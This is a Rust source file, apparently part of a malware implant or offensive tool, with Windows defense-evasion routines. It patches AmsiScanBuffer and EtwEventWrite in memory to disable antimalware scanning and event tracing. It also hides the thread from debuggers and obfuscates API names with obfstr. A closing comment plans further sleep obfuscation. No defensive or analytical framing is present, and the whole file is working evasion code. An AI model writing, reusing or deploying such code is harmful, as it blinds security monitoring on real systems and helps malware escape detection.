use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS, PAGE_EXECUTE_READWRITE};
use windows::Win32::System::Threading::GetCurrentThread;
use obfstr::obfstr;

// patches both AMSI (AmsiScanBuffer -> ret E_INVALIDARG) and ETW (EtwEventWrite -> ret)
pub unsafe fn patch_amsi_etw() {
    // ETW: ntdll!EtwEventWrite -> xor eax,eax; ret  (STATUS_SUCCESS, no event logged)
    if let Ok(ntdll) = GetModuleHandleA(windows::core::PCSTR(obfstr!("ntdll.dll").as_ptr())) {
        if let Some(addr) = GetProcAddress(ntdll, windows::core::PCSTR(obfstr!("EtwEventWrite").as_ptr())) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 3, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 3] = [0x33, 0xC0, 0xC3];   // xor eax,eax ; ret
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 3);
            let _ = VirtualProtect(addr as *const _, 3, old, &mut old);
        }
    }
    // AMSI: amsi.dll!AmsiScanBuffer -> mov eax, E_INVALIDARG; ret 0x18
    if let Ok(amsi) = LoadLibraryA(windows::core::PCSTR(obfstr!("amsi.dll").as_ptr())) {
        if let Some(addr) = GetProcAddress(amsi, windows::core::PCSTR(obfstr!("AmsiScanBuffer").as_ptr())) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 8, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 8] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 8);
            let _ = VirtualProtect(addr as *const _, 8, old, &mut old);
        }
    }
}

// ThreadHideFromDebugger — debugger can't see this thread's events
pub unsafe fn hide_threads() {
    if let Ok(ntdll) = GetModuleHandleA(windows::core::PCSTR(obfstr!("ntdll.dll").as_ptr())) {
        if let Some(nt_set) = GetProcAddress(ntdll, windows::core::PCSTR(obfstr!("NtSetInformationThread").as_ptr())) {
            let func: unsafe extern "system" fn(
                windows::Win32::Foundation::HANDLE, u32, *const core::ffi::c_void, u32
            ) -> i32 = std::mem::transmute(nt_set);
            let _ = func(GetCurrentThread(), 0x11, std::ptr::null(), 0);
        }
    }
}

// BUGFIX #4: secure_sleep removed — it was the only direct_syscall user and
//   direct_syscall was broken for 5+ args. Sleep obfuscation can be re-added
//   via VirtualProtect + XOR (no syscall needed) or Ekko-style APC timer.